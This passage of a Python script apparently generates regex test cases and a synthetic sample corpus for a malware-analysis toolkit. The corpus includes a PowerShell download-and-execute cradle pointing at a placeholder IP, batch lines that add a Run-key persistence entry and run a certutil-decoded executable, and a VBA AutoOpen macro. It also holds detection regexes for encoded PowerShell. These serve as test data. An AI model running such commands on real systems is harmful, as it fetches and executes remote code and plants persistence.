        rb'(?<=\b)a', rb'(?<=^)a', rb'(?<=(a))b\1', rb'(a)(?<=\1)', rb'(?<=(a)\1)', rb'(?<!)', rb'(?!)', rb'(?=)',
        rb'(?<=)', rb'(?=a)*', rb'(?<=a)+b', rb'(?=a)a', rb'(?=a)b', rb'(?!a)a', rb'(?!a)b', rb'(?=ab)a(?=b)b',
        rb'(?=(a)(b))', rb'(?=(a))(?=(b))', rb'(?=(a)|(b))', rb'(?!(a))', rb'(?!(a))b', rb'(?=.*c)a', rb'(?!.*c)a',
        rb'(?=a+)a', rb'(?=(a+))a\1', rb'(?=(a+?))a\1', rb'(?=(?:a|b)+c)', rb'(?<=a)(?<=a)b', rb'(?<=aa)b', rb'(?<=a)(?<!b)',
        rb'(?<!^)a', rb'(?<!\A)a', rb'(?<=\n)a', rb'(?<=a\n)b', rb'(?<=.)a', rb'(?<=..)a', rb'(?<=[ab])b', rb'(?<=[^a])b',
        rb'(?<=a|b)c', rb'(?<=ab|ba)', rb'(?<=(?:ab){2})c', rb'(?<=a{2,2})b', rb'(?<=a{1,2})b', rb'(?<=a?)b', rb'(?<=a+)b',
        rb'(?<=(a|b))c', rb'(?<=(a)|(b))c', rb'(?<=(?=a)a)b', rb'(?<=(?!b)a)b', rb'(?<=(?<=a)a)a', rb'(?<=a(?=b))b',
        rb'(?<!a(?=b))b', rb'(?<=a)$', rb'(?<=a)\Z', rb'(?<!a)$', rb'^(?=a)', rb'^(?!a)', rb'(?=$)', rb'(?!$)', rb'(?=\n)',
        rb'(?<=', rb'(?<!', rb'(?=', rb'(?!', rb'(?<a)', rb'(?<', rb'(?<=a', rb'(?=a', rb'(?=a)+', rb'(?=a)?', rb'(?=a){2}',
        rb'(?!a)*', rb'(?<!a)*b', rb'(?=a)*?a', rb'(?:(?=a))*a', rb'(?:(?=a)a)*', rb'(?:(?!b).)*', rb'(?:(?!b).)*b',
        rb'(?:(?<!a)b)+', rb'(?:a(?=b)|b)+', rb'(a)(?=b)|(a)(?=c)', rb'(?=(?P<n>a))(?P=n)', rb'(?<=(?P<n>a))b(?P=n)',
        rb'(?P<n>a)(?<=(?P=n))', rb'(?<=(?P<n>a)(?P=n))', rb'(a)(?<=(?(1)a|b))', rb'(?<=(a)(?(1)a|b))', rb'(?<=\1)(a)',
        rb'(a)b(?<=\1b)', rb'(a+)b(?<=\1b)', rb'(?<=a\b)', rb'(?<=\Ba)', rb'(?<=a)(?=b)', rb'(?<!a)(?!b)', rb'(?=a)(?<!a)',
        rb'(?<=abc)', rb'(?<!abc)c', rb'(?<=(?i:a))b', rb'(?i)(?<=a)b', rb'(?<=a(?#c))b', rb'(?<=a|a)b', rb'(?<=(?:a|b)c)d',
        rb'(?<=a(?:b|c))d', rb'(?<=(?:a|bc))d', rb'(?<=a{0})b', rb'(?<=(?:))b', rb'(?<=()|a)', rb'(?<=x*)', rb'(?<=x?)',
        rb'(?<=a)|b', rb'(?<=a|)b', rb'(?<!a|)b', rb'(?<=[a-c]{2})', rb'(?<=\w\W)', rb'(?<=\d)|(?<=\s)a',
    ], [b'', b'a', b'ab', b'abc', b'ba', b'aaa', b'a\nb\n', b'a b', b'b', b'aa', b'abe', b'cde', b'aab', b'abcd', b'acd',
        b'bcd', b'ababc', b'a\nb', b'\na', b'bb', b'cb', b'aB', b'a-', b'ad', b'bca'])
    cases += H('backref', [
        rb'(a+)\1', rb'(a)(b)\2\1', rb'(?i)(a)\1', rb'(a)(?i:\1)', rb'(?P<q>["\'])(.*?)(?P=q)', rb'(a*)\1', rb'()\1',
        rb'(a)|\1', rb'(\1)', rb'(a\1)', rb'(?:(a)|b)\1', rb'(a|b)\1', rb'(a|b)+\1', rb'(.)\1', rb'(..)\1', rb'(.+)\1',
        rb'(.+?)\1', rb'(.*)\1', rb'(.*?)\1', rb'(.)(.)\2\1', rb'(?:(.)\1)+', rb'(.)\1{2}', rb'(.)\1*', rb'(.)\1+?',
        rb'(.)\1?+', rb'(a)?\1', rb'(a)?\1b', rb'(a)*\1', rb'(?:(a)\1)*', rb'(a|)\1', rb'(a|)\1+', rb'(a*)*\1',
        rb'(a)\1\1', rb'(a)(?:\1)', rb'(a)(\1)', rb'(a)(\1)\2', rb'((a)\2)', rb'((a)\1)', rb'(a)(?=\1)', rb'(a)(?!\1)',
        rb'(a)b(?<=\1b)\1', rb'(?i)(.)\1', rb'(?i)(a)(?-i:\1)', rb'(?i:(a))\1', rb'(A)(?i:\1)', rb'(?i)([a-c]+)\1',
        rb'(\w+) \1', rb'(\w+)\W\1', rb'\b(\w)\w*\1\b', rb'(?P<a>.)(?P<b>.)(?P=b)(?P=a)', rb'(.)\x31', rb'(.)\061',
        rb'(.)\1 1', rb'(.)(?:\1)1', rb'(.)\11', rb'(.)\0011', rb'(.)[\1]', rb'(a)\1{0}', rb'(a)(b)?\2', rb'(a)(b)?\2?c',
        rb'(?:(a)|(b))\2', rb'(?:(a)|(b))+\1\2', rb'(a)(?:b|\1)+', rb'(\n)\1', rb'(^)\1a', rb'(\b)\1a', rb'($)\1',
        rb'(?=(a))\1', rb'(?=(.))\1\1', rb'(?:(?=(.)).)\1', rb'(?<=(.))\1', rb'(.)(?<=\1\1)',
    ], S_WORDS + [b'aaaa', b'abba', b'aA', b'Aa', b'"a\'b"', b"'x'", b'abab', b'abcabc', b'aabb', b'a1', b'aa1', b'ab ab',
                   b'ab-ab', b'abca', b'AbCaBc', b'a\x01', b'\n\n', b'aab', b'abb', b'abAB', b'xyzzy', b'a a', b'toot'])
    cases += H('conditional', [
        rb'(a)?(?(1)b|c)', rb'(a)?(?(1)b)', rb'(?(1)a|b)', rb'(?(1)a|b)(c)', rb'(?P<n>a)?(?(n)b|c)', rb'(?(x)a)',
        rb'(a)(?(1)b|c|d)', rb'(?(0)a)', rb'(a)?(?(1)|c)', rb'(a)?(?(1)b|)', rb'(?:(a)|b)(?(1)c|d)', rb'(a)?(?(1)\1)x',
        rb'(a)?(?(1)', rb'(a)?(?(1)b', rb'(a)?(?(1', rb'(a)?(?()b)', rb'(a)?(?(2)b)', rb'(a)?(?(01)b|c)', rb'(a)?(?(1a)b)',
        rb'(a)?(?( 1)b)', rb'(a)?(?(-1)b)', rb'(a)?(?(1)b|c)*', rb'(?:(a)?(?(1)b|c))+', rb'(a)?(?(1)(b)|(c))',
        rb'(a)?(?(1)b|c)(?(1)d|e)', rb'(a)?(b)?(?(1)(?(2)x|y)|z)', rb'(?(1)a|b)(?P<n>c)?', rb'(?:(?(1)a|b)(c)?)+',
        rb'(a)?(?(1)a*|b*)', rb'(a)?(?(1)a+|b+)c', rb'(a)?(?(1)(?:a|b)|c)', rb'(a)?(?(1)a|b|c)', rb'(a)?(?(1)(?:b|c)|d)',
        rb'(?P<a>a)?(?(a)(?P=a)|b)', rb'(a)?(?(1)^|$)', rb'(a)*(?(1)b|c)', rb'(a)*?(?(1)b|c)', rb'(?:(a)|(b))(?(2)c|d)',
        rb'(?:(a)|(b))*(?(1)c|d)', rb'((a)|b)(?(2)c|d)', rb'(?=(a))?(?(1)a|b)', rb'(?!(a))(?(1)a|b)', rb'()(?(1)a|b)',
        rb'()?(?(1)a|b)', rb'(?(1)a|b)|(c)', rb'(c)|(?(1)a|b)', rb'(a)?(?i:(?(1)B|C))', rb'(?(1)a)(b)', rb'(?(2)a)(b)',
        rb'(a)?(?(1)b)+', rb'(a)?(?(1)b|c){2}', rb'(a)?(?(1)b|c)?', rb'(a)?(?(1)b|c)*?d', rb'(?(1073741823)a)',
        rb'(?(1073741822)a)', rb'(?(99999999999999999999)a)', rb'(a)?(?<=(?(1)a|b))c',
    ], S_WORDS + [b'ab', b'c', b'ac', b'bc', b'ad', b'bd', b'aax', b'x', b'abd', b'ce', b'abxyz', b'bcb', b'cb', b'aB', b'C',
                   b'abb', b'abab', b'cc', b'bcd', b'abcd', b'aac'])
    cases += H('flags', [
        rb'abc', rb'(?i)abc', rb'(?i:a)bc', rb'(?-i:a)bc', rb'a(?i)b', rb'(?i)', rb'(?im)^a$', rb'(?s).', rb'(?s:.).',
        rb'(?m:^a$)', rb'(?x) a b # c' + b'\n d', rb'(?x: a b ) c', rb'(?-x: a) b', rb'(?a)\w', rb'(?u)a', rb'(?i-i:a)',
        rb'(?-:a)', rb'(?i-:a)', rb'(?z:a)', rb'(?ii)a', rb'(?i', rb'(?#x)(?i)a', rb'a|(?i)b', rb'(?i)a|B',
        rb'(?i:[a-z]+)[a-z]', rb'(?i)[^a-z]+', rb'(?i)\x41', rb'(?i)[\x41-\x43]', rb'(?ims)a.^b$', rb'(?i)(?m)a',
        rb'(?i)(?i)a', rb'(?i:(?-i:a)b)', rb'(?i:a(?-i:b)c)', rb'(?-i:(?i:a)b)', rb'(?s-i:a.)', rb'(?i-s:a.)',
        rb'(?im-sx:a)', rb'(?a:a)', rb'(?a-i:a)', rb'(?-a:a)', rb'(?aL)a', rb'(?au)a', rb'(?i)(a)(?-i:b)\1',
        rb'(?i:a)|b', rb'(?:(?i)a)', rb'((?i)a)', rb'(?i)*', rb'(?i:)', rb'(?i:', rb'(?i)a(?#', rb'(?-i)a', rb'(?-)a',
        rb'(?i-)a', rb'(?i-m)a', rb'(?mi)^A$', rb'(?si).A', rb'(?i)a{2}', rb'(?i)(?:ab)+', rb'(?i)a*+', rb'(?i)a|b|C',
        rb'(?i)[ab]|C', rb'(?i)\w\W', rb'(?i)a\b', rb'(?m)a$', rb'(?m)^b', rb'(?s)a.b', rb'(?s)^.*$', rb'(?i:A)(?m:$)',
        rb'(?i:a|B)c', rb'(?i:a)*', rb'(?i:a)+b', rb'(?i:[a])+b', rb'(?i:.)+b', rb'(?s:.)*b', rb'(?i:a)*?B',
        rb'(?i:(a))\1', rb'(?i)(?<=a)B', rb'(?i)(?>a)B', rb'(?i)(?=a)A', rb'(?i)(a)?(?(1)B|C)', rb'(?P<n>(?i)a)',
        rb'(?i )a', rb'(?I)a', rb'(?M)a', rb'(?S)a', rb'(?X)a', rb'(?t)a', rb'(?i:a)(?m:b)(?s:c)(?x:d)',
    ], S_WORDS + [b'aBC', b'abC', b'Abc', b'A\nb', b'a\nB', b'\n\n', b'\na', b'ab c', b' a b', b'abcd', b'a b d', b'AA', b'aAb',
                   b'ABAB', b'aB', b'Ab', b'a\n', b'A\n', b'a.', b'aXb', b'a\nb', b'AbA', b'aba', b'abA'])
    cases += H('flags', [rb'abc', rb'(?-i:a)bc', rb'(?-i:a)B', rb'[a-c]+', rb'(a)\1', rb'(?-i:(a))\1', rb'(?-i:(a)\1)',
                         rb'a|B', rb'(?-i:a|B)c', rb'\x61', rb'[^b]', rb'(?-i:[^b])', rb'(?-i:[a-c])+', rb'(?-i:a)*A'],
               [b'ABC', b'aBC', b'Abc', b'aB', b'aA', b'AA', b'Bc', b'bC', b'aaA', b'abc'], flags='i')
    cases += H('verbose', [
        rb'a b', rb'a\ b', rb'[a b]', b'a #c\nb', rb'a{1, 2}', rb'a * ', rb'( ?:a)', rb'\#a # c', rb'a#', rb'\ ',
        b'a\n|\nb', b' a | b ', b'( a ) ( b )', b'(?P<n> a )', b'(?: a )', b'(? :a)', b'(?i: A ) b', b'a # (\n b',
        b'[ ]', b'[#]', b'[a #]', b'a\\\nb', b'a\tb', b'a\rb', b'a\x0bb', b'a\x0cb', b'a \\# b', b'a {2}', b'a{2} ',
        b'a + ?', b'a +?', b'a (?# c ) b', b'(?-x: a b)', b'(?-x: a ) b', b'(?-x:#)a', b'(?-x: #)\n', b'# only comment',
        b'#', b'', b' ', b' * ', b'a | # x\n b', b'(?= a ) a', b'(?<= a ) b', b'(?> a ) b', b'(a) (?(1) b | c )',
        b'(a) \\1', b'(a) (?P=x)', b'\\x41 \\x42', b'\\101 1', b'a \\ b', b'(?x) a', b' (?x) a', b'# c\n(?x) a',
        b'(?x)(?-x: a) b', b'(?-x:(?x: a ) b)', b'a\\ ', b'\\  a', b'a{1,2 }', b'a{ 1,2}', b'[\\ ]', b'\\\n',
    ], [b'ab', b'a b', b'a', b'b', b'#a', b'a#', b' ', b'aa', b'a{1, 2}', b'a a', b'Ab', b'A b', b' a b', b' a b)', b'a\nb',
        b'a\tb', b'a # b', b'a#b', b'', b'#', b'AB', b'A 1', b'a  b', b'a{2}', b'aa ', b'a\\', b' a ', b'\n', b'abc', b'ac',
        b'aba', b' a', b'a ', b'a{1,2 }', b'a{ 1,2}', b' #\n'], flags='x')
    cases += H('verbose', [rb'(?x) a b', rb' (?x) a', rb'a(?x: b c )d', rb'(?x: a # c' + b'\n)b', rb'(?x:[ ])', rb'(?x:\ )',
                           rb'(?x:a{2} )', rb'(?x: (?-x: ) )', rb'(?x)' + b'\n# c\n a', rb'(?ix) A b', b'a|(?x: b )',
                           b'(?x: a | b )', b'(?x) a | b ', b' a |(?x: b )', b'(?x:#)', b'(?x:#\n)', b'(?x:a#)b)'],
               [b'ab', b'a b', b' a', b'abcd', b'a b c d', b' ', b'aa', b'aa ', b'a', b'AB', b'b', b' b', b' a ', b'', b'a#)b'])
    cases += H('empty-match', [
        rb'', rb'a*', rb'a*?', rb'\b', rb'(?=a)', rb'a|', rb'$', rb'^', rb'(?m)$', rb'(?m)^', rb'x*', rb'a??', rb'\d*?',
        rb'(?:a|)', rb'a*+', rb'(?:)', rb'a|\b', rb'|a', rb'(a)|', rb'(?<=a)', rb'(?<!a)', rb'\B', rb'(?!a)', rb'()',
        rb'(a*)', rb'(a*?)', rb'(|a)', rb'a?', rb'a?+', rb'(?:a?)*', rb'\b|a', rb'^|a', rb'$|a', rb'a|^', rb'a|$',
        rb'(?m)^|$', rb'(?m)^|\n', rb'\n|(?m)$', rb'(?=\n)', rb'(?<=\n)', rb'a*|b', rb'b|a*', rb'(?:a|b)*?', rb'[ab]*',
        rb'[ab]*?', rb'a{0}', rb'a{0,1}?', rb'(?:ab)*', rb'(?:ab)?', rb'\Z', rb'\A', rb'\A|\Z', rb'(?<=a)|(?=a)',
        rb'(?=a)|(?<=a)', rb'\b\b', rb'(?:\b)*', rb'a*?$', rb'a*$', rb'^a*', rb'^a*?', rb'(?<=b)a*', rb'a*(?=b)',
        rb'(?:a(?=a))?', rb'.??', rb'.*', rb'.*?', rb'(?s).*', rb'(?s).*?', rb'(?m)^.*$', rb'\s*', rb'\w*', rb'\W*',
        rb'(\w*)(\W*)', rb'(a)?', rb'(a)*', rb'(a)??', rb'(?:(a)|)', rb'(?:|(a))', rb'(a|)*', rb'(|a)*', rb'(?>a*)',
        rb'(?>)', rb'(?>|a)', rb'(?>a|)',
    ], [b'', b'a', b'ab', b'aab', b'aaa', b'a\nb\n', b'\n', b'a b', b'b', b'baac', b'a\n\nb', b'xaxbx', b'abba', b' ab cd '],
        templates=[rb'-'])
    cases += H('split', [
        rb',', rb'(,)', rb'(,)|(;)', rb'\s+', rb'x', rb'(a)(b)?', rb'[,;]', rb',|;', rb'(?:,)+', rb'(,)+', rb'(,)*',
        rb',*', rb',?', rb'(?=,)', rb'(?<=,)', rb'\b', rb'\W', rb'(\W)', rb'\W+', rb'(\W+)', rb'\W*', rb'(\W*)',
        rb'', rb'()', rb'(a)|(,)', rb'((a)|,)', rb'^', rb'$', rb'(?m)^', rb'(?m)$', rb'\n', rb'(\n)', rb'\r?\n',
        rb'a', rb'aa', rb'a+', rb'a*', rb'(a+)', rb'(a*)', rb'(?P<s>,)', rb'(,)(;)?',
    ], [b'a,b;c', b'a,,b', b',a,', b'', b'a', b'a b  c', b' a ', b'ab,ab', b'aaa', b'a;b,c;d,e', b',', b',,', b'a\nb\r\nc\n',
        b'baab', b'banana', b';;', b'x,y;z', b'a, b; c'])
    cases += H('template', [rb'(a)(b)?', rb'(?P<n>a)|(?P<x>b)', rb'a', rb'(a)(b)(c)(d)(e)(f)(g)(h)(i)(j)(k)',
                            rb'(?P<x>\w)(\w)?', rb'(.)(?P<n>.)?', rb'()', rb'(?P<_>.)'],
               [b'ab', b'a', b'ba', b'xaby', b'abcdefghijk', b'', b'abc', b'aab'], templates=TEMPLATES)
    cases += H('real-world', [
        rb'(?i)\b[a-z0-9._%+-]+@[a-z0-9.-]+\.[a-z]{2,}\b', rb'\b(?:\d{1,3}\.){3}\d{1,3}\b', rb'(?m)^\s*#.*$',
        rb'[A-Za-z0-9+/]{4,}={0,2}', rb'(?:[0-9a-fA-F]{2})+', rb'(?i)https?://[^\s"\'<>]+', rb'"(?:[^"\\]|\\.)*"',
        rb"'(?:[^'\\]|\\.)*'", rb'(?s)/\*.*?\*/', rb'//[^\n]*', rb'\b0x[0-9a-fA-F]+\b', rb'(?<![\w.])\d+(?:\.\d+)?(?![\w.])',
        rb'(?i)<(\w+)[^>]*>(.*?)</\1>', rb'(\w+)\s*=\s*("[^"]*"|\S+)', rb'(?m)^(\w+):\s*(.*?)\s*$', rb'\$\{(\w+)\}',
        rb'%([0-9a-fA-F]{2})', rb'\\x([0-9a-fA-F]{2})', rb'(?i)(?:[a-z]:)?(?:\\[^\\/:*?"<>|\r\n]+)+', rb'\s+$', rb'^\s+',
        rb'(?m)\s+$', rb'[\x00-\x08\x0e-\x1f\x7f-\xff]+', rb'(?:[\x20-\x7e]\x00){4,}', rb'[\x20-\x7e]{4,}', rb'\r\n|\r|\n',
        rb'(?i)powershell(?:\.exe)?\s+(?:-\w+\s+)*-e(?:nc(?:odedcommand)?)?\s+([A-Za-z0-9+/=]+)', rb'(\d+)-(\d+)',
        rb'(?P<year>\d{4})-(?P<month>\d\d)-(?P<day>\d\d)', rb'(?:^|,)("(?:[^"]|"")*"|[^,]*)', rb'\b(\w+)\s+\1\b',
        rb'(?i)\bchr\w?\(\s*(\d+)\s*\)', rb'(?s)-----BEGIN ([A-Z ]+)-----(.+?)-----END \1-----', rb'[^\x00]+',
        rb'(?:\x00|\xff){2,}', rb'MZ.{0,200}?PE\x00\x00', rb'(?s)MZ.{0,200}?PE\x00\x00', rb'\A(?:\x7fELF|MZ)',
    ], [b'Contact bob@example.com or ALICE@EXAMPLE.ORG; visit http://example.com/a?b=c&d=%20e and HTTPS://x.y/z.',
        b'ip 10.0.0.1, 192.168.100.200:8080 not 1.2.3 or 1234.5.6.7; pi=3.14159 v1.2.3 0xDEADBEEF 0x1g',
        b'# comment\n  # indented\nkey: value  \nother:thing\n\nx = "quoted \\" str" y=unquoted z = \'single\'\n',
        b'/* multi\nline */ int x = 0x10; // trailing\nchar *s = "a\\"b"; /* second */',
        b'<b>bold</b> <I>mixed</i> <a href="x">link</a> ${HOME} ${} %41%zz%2f \\x41\\x4g',
        b'C:\\Windows\\System32\\cmd.exe /c d:\\tmp\\a b.txt \\\\server\\share\\file',
        b'a\x00b\x00c\x00d\x00e\x00\x00\x00\xff\xffhello world\x01\x02\x7f\x80binary\r\nline2\rline3\n',
        b'powershell.exe -nop -w hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA== 2023-10-31 1-2 10-20',
        b'a,"b,c",,"d""e",f\n the the cat sat sat on Chr(65) & ChrW( 66 )',
        b'-----BEGIN CERTIFICATE-----\nMIIBIjANBgkq\nhkiG9w0BAQEF\n-----END CERTIFICATE-----\n-----BEGIN X-----y-----END Y-----',
        b'MZ\x90\x00\x03\x00\x00\x00' + b'\x00' * 50 + b'PE\x00\x00L\x01', b'\x7fELF\x02\x01\x01', b'', b'   lead and trail   \n\n'],
        templates=[rb'[\1]', rb'\g<0>!'], light=False)
    cases += H('nesting', [b'(' * 50 + b'a' + b')' * 50, b'(?:' * 200 + b'a' + b')' * 200, b'(?:' * 100 + b'a' + b')*' * 100,
                           b'(' * 100 + b'a' + b')?' * 100, b'(?=' * 60 + b'a' + b')' * 60, b'(?:a|' * 60 + b'b' + b')' * 60,
                           b'(?>' * 60 + b'a' + b')' * 60, b'a?' * 30 + b'a' * 30, b'(?:a?){30}a{30}', b'(' * 300 + b')' * 300,
                           b'(' * 2000 + b'a' + b')' * 2000, b'(?:' * 2000 + b'a' + b')' * 2000],
               [b'a', b'aa', b'b', b'', b'a' * 30, b'a' * 45], light=True)
    return cases


def write_hand(oracle):
    writer = Writer(oracle, slow_threshold=5)
    for feature, pattern, flags, subjects, options in hand_cases():
        extra = feature in ('empty-match', 'split', 'anchor', 'lookaround', 'dot')
        full, reduced = battery(options.get('templates'), options.get('light', False), extra)
        plan = [(subject, full, reduced) for subject in subjects]
        writer.add(feature, pattern, flags, plan)
    writer.write(OUT / 'hand.jsonl')


# --------------------------------------------------------------------------------------------
# long subjects: stack safety
# --------------------------------------------------------------------------------------------

def write_big(oracle):
    writer = Writer(oracle, slow_threshold=60)
    MB = 1 << 20

    def rep(data: bytes, n: int):
        return {'rep': data.hex(), 'n': n}

    table = [
        (rb'(?:a|b)*', '', rep(b'ab', MB // 2), 'm fm s it'),
        (rb'(?:ab|cd)*', '', rep(b'abcd', 100000), 'm fm s it'),
        (rb'(?:ab|cd)*e', '', rep(b'abcd', 100000), 'm'),
        (rb'(ab|cd)*', '', rep(b'abcd', 100000), 'm fm'),
        (rb'(?:ab|cd)*?$', '', rep(b'abcd', 100000), 'm'),
        (rb'(?:ab|cd)*+', '', rep(b'abcd', 100000), 'm fm'),
        (rb'(?>(?:ab|cd)*)', '', rep(b'abcd', 100000), 'm'),
        (rb'.*', 's', rep(b'ab\n', 400000), 'm fm s it'),
        (rb'.*', '', rep(b'ab\n', 100000), 'm s it'),
        (rb'.*?x', 's', rep(b'ab\n', 400000), 'm'),
        (rb'.*x', 's', rep(b'ab\n', 400000), 'm'),
        (rb'(a|b)*c', '', rep(b'ab', 100000), 'm'),
        (rb'(?:a|b)*?c', '', rep(b'ab', 100000), 'm'),
        (rb'(a)*', '', rep(b'a', MB), 'm fm s'),
        (rb'(a)*?$', '', rep(b'a', 200000), 'm'),
        (rb'(?:a(?=a)|a)*', '', rep(b'a', 200000), 'm fm'),
        (rb'[ab]*c', '', rep(b'ab', MB // 2), 'm'),
        (rb'(?:\w\w)+$', '', rep(b'ab', 200000), 'm s'),
        (rb'((a)|(b))*', '', rep(b'ab', 150000), 'm fm'),
        (rb'(?:(a)|(b))*?$', '', rep(b'ab', 100000), 'm'),
        (rb'(?:a?b?)*', '', rep(b'ab', 200000), 'm fm'),
        (rb'(?:(?:a|b)(?:a|b))*', '', rep(b'ab', 200000), 'm fm'),
        (rb'(?:ab)+', '', rep(b'ab', 300000), 's fm'),
        (rb'(?:ab){1,400000}', '', rep(b'ab', 300000), 'm'),
        (rb'(?:ab)*?c', '', rep(b'ab', 200000), 'm'),
        (rb'(?:a|b)+?$', 'm', rep(b'ab', 100000), 'm'),
        (rb'(?:[^"\\]|\\.)*', '', rep(b'ab\\"', 150000), 'm fm'),
        (rb'"(?:[^"\\]|\\.)*"', '', rep(b'"ab\\""', 50000), 'it'),
        (rb'(?:x|(?=a)a|b)*', '', rep(b'ab', 100000), 'm'),
        (rb'(?:(ab)\1)*', '', rep(b'abab', 100000), 'm fm'),
        (rb'ab', '', rep(b'ab', 200000), 'it'),
        (rb'\w+', '', rep(b'abc ', 200000), 'it'),
        (rb'', '', rep(b'a', 100000), 'it'),
        (rb'(?:(?!c).)*', 's', rep(b'ab', 200000), 'm fm'),
        (rb'(?<=b)a', '', rep(b'ab', 200000), 'it'),
        (rb'(?:a|b)*', 'i', rep(b'aB', 200000), 'fm'),
    ]
    for pattern, flags, subject, ops in table:
        writer.add('big', pattern, flags_of(flags), [(subject, ops.split(), None)])
    writer.write(OUT / 'big.jsonl')


# --------------------------------------------------------------------------------------------
# (2) the patterns of refinery against a corpus
# --------------------------------------------------------------------------------------------

def corpus():
    rng = random.Random(0x5EED)
    noise = bytes(rng.getrandbits(8) for _ in range(700))
    blob = bytes(rng.getrandbits(8) for _ in range(180))
    b64 = base64.b64encode(blob)
    text = (
        b'On 2021-03-04 at 12:30:45 the host update.example.com (10.20.30.40) contacted '
        b'https://user:pass@cdn.example.org:8443/path/to/file.php?id=1&name=a%20b#frag and '
        b'hxxp://evil[.]example[.]net/gate.php, then ftp://198.51.100.7/pub/x.bin. Mail: john.doe@example.co.uk, '
        b'admin@sub.domain.example.com. Hashes: d41d8cd98f00b204e9800998ecf8427e, '
        b'da39a3ee5e6b4b0d3255bfef95601890afd80709 and '
        b'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855. '
        b'GUID {6B29FC40-CA47-1067-B31D-00DD010662DA} or 123e4567-e89b-12d3-a456-426614174000.\n'
    )
    paths = (
        b'C:\\Users\\Public\\Documents\\report final.docx "C:\\Program Files (x86)\\Vendor\\app.exe" -k '
        b'%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\run.lnk \\\\fileserver\\share$\\dir\\a.txt '
        b'/usr/local/bin/python3 ~/.ssh/id_rsa /etc/passwd ./relative/path.sh ../up/one.txt /tmp/a b/c '
        b'%TEMP% %SystemRoot%\\System32 $HOME ${PATH} $env:USERPROFILE D:\\x.y.z\\file.tar.gz\n'
    )
    ips = (
        b'127.0.0.1 0.0.0.0 255.255.255.255 256.1.1.1 1.2.3.4.5 192.168.1.1:443 [::1]:80 ::1 fe80::1ff:fe23:4567:890a '
        b'2001:0db8:85a3:0000:0000:8a2e:0370:7334 2001:db8::ff00:42:8329 ::ffff:192.0.2.128 1.2.3 01.02.03.004 '
        b'8.8.8.8, 8.8.4.4; 10.0.0.256 version 1.10.2.3000 3ffe:1900:4545:3:200:f8ff:fe21:67cf\n'
    )
    numbers = (
        b'0 7 -12 +33 0x1F 0XdeadBEEF 0b1011 0o17 017 1e10 -3.5E-7 .5 5. 3.14 1,000 100% 12345678901234567890 '
        b'0x 0b2 1L 2u 3UL 0x10h &H1F &O17 1.0f 6.02e23 0xFFFFFFFFFFFFFFFF 1_000 12:34:56 99h\n'
    )
    powershell = (
        b'$c = New-Object System.Net.WebClient; $u = "http://198.51.100.23/a.ps1";\n'
        b"IEX ($c.DownloadString($u)); $s = 'it''s a string'; $t = \"esc `\" quote $($x.y) `n\"\n"
        b'[Convert]::FromBase64String("' + b64[:64] + b'") | Set-Content -Path "$env:TEMP\\out.bin" -Encoding Byte\n'
        b'$a = @(1, 2, 3, 0x10); $b = @("one", "two", \'three\'); $h = @{k = 1; j = "v"}\n'
        b'powershell.exe -NoP -NonI -W Hidden -Enc ' + base64.b64encode('Write-Host 1'.encode('utf-16le')) + b'\n'
    )
    vba = (
        b'Sub AutoOpen()\n    Dim s As String, n As Long\n    s = "cmd /c " & Chr(34) & "calc.exe" & Chr$(34) & vbCrLf\n'
        b'    s = s + "say ""hi"" there" & ChrW(&H41) & Chr(65 + 1)\n    n = &HFF + &O17 + 123& + 45% + 6.5! + 7#\n'
        b'    Shell Environ("COMSPEC") & " /c echo " & s, vbHide\n    x = Array(1, 2, 3) : y = "a" & "b" & _\n        "c"\nEnd Sub\n'
    )
    javascript = (
        b'var a = [72, 101, 108, 108, 111], s = "h\\x65llo \\u0041 \\"q\\"", t = \'single \\\' q\';\n'
        b'var u = unescape("%68%74%74%70%3A%2F%2Fexample.com"); eval(String.fromCharCode(97,98,99));\n'
        b'var arr = ["a", "b", "c"]; var hex = [0x4d, 0x5a, 0x90, 0x00]; var f = [1.5, -2.5e3, .25];\n'
        b'/* comment */ function f(x) { return x ? x * 2 : 0; } // done &lt;b&gt; &amp; &#65; &#x41; &nbsp;\n'
    )
    batch = (
        b'@echo off\r\nset "V=%~dp0"\r\ncmd.exe /c "echo hello & ping -n 1 127.0.0.1 > nul"\r\n'
        b'start "" "%ProgramFiles%\\Internet Explorer\\iexplore.exe" http://example.com/\r\n'
        b'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Upd /t REG_SZ /d "C:\\Users\\Public\\u.exe" /f\r\n'
        b'for /f "tokens=1,2 delims==" %%a in (cfg.ini) do set %%a=%%b\r\ncertutil -decode a.b64 a.exe & a.exe ^& echo done\r\n'
    )
    csource = (
        b'#include <stdio.h>\nstatic const unsigned char key[] = {0xde, 0xad, 0xbe, 0xef, 0x00, 0x11};\n'
        b'int main(void) { char *p = "str\\n\\t\\"x\\""; int v[] = {1, 2, 3}; return printf("%s %d\\n", p, v[0]); }\n'
    )
    pem = (
        b'-----BEGIN PUBLIC KEY-----\n' + b'\n'.join(base64.b64encode(noise[k:k + 48]) for k in range(0, 192, 48))
        + b'\n-----END PUBLIC KEY-----\n-----BEGIN RSA PRIVATE KEY-----\nMIIEow==\n-----END RSA PRIVATE KEY-----\n'
    )
    hexdump = b''.join(
        b'%08x: %s  %s\n' % (
            k, b' '.join(b'%02x' % c for c in noise[k:k + 16]),
            bytes(c if 32 <= c < 127 else 46 for c in noise[k:k + 16])
        ) for k in range(0, 96, 16)
    ) + b'00000000  4d 5a 90 00 03 00 00 00  04 00 00 00 ff ff 00 00  |MZ..............|\n' \
        + b'4D5A9000 03000000 04000000 FFFF0000\n4d 5a 90 00 03 00 00 00\n\\x4d\\x5a\\x90\\x00 0x4d,0x5a,0x90,0x00\n'
    uu = b'begin 644 file.bin\n' + binascii.b2a_uu(blob[:45]) + binascii.b2a_uu(blob[45:60]) + b'`\nend\n'
    encodings = (
        b'hex: ' + blob[:40].hex().encode() + b' HEX: ' + blob[:20].hex().upper().encode()
        + b' b64: ' + b64 + b' b64url: ' + base64.urlsafe_b64encode(blob[:50]) + b' b32: ' + base64.b32encode(blob[:35])
        + b' b85: ' + base64.b85encode(blob[:60]) + b' a85: ' + base64.a85encode(blob[:60], adobe=True)
        + b' url: ' + b''.join(b'%%%02X' % c for c in blob[:20]) + b' mixed%20url%2Fenc+oded'
        + b' b58: 5HueCGU8rMjxEXxiPuD5BDku4MkFqeZyd4dZ1jvhTVqvbTLvyTJ 3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy'
